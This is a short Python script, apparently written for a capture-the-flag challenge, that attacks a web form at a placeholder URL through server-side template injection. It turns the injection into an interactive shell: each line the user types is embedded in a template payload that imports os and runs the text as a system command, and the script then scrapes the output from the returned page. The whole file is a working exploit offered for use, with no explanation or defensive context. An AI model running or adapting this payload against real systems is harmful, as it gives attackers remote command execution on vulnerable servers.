#! /usr/bin/env python3

import requests
import re

main_url = "http://url.net:port/announce"

while True:

  user_input = input("[~] > ")

  data_post = {
        "content": '{{self.__init__.__globals__.__builtins__.__import__("os").popen("' + user_input + '").read()}}'
    }

  r = requests.post(main_url, data=data_post)
  response = re.findall(r'align="center">(.*)</h1>', r.text, re.DOTALL)[0]
  print(response)
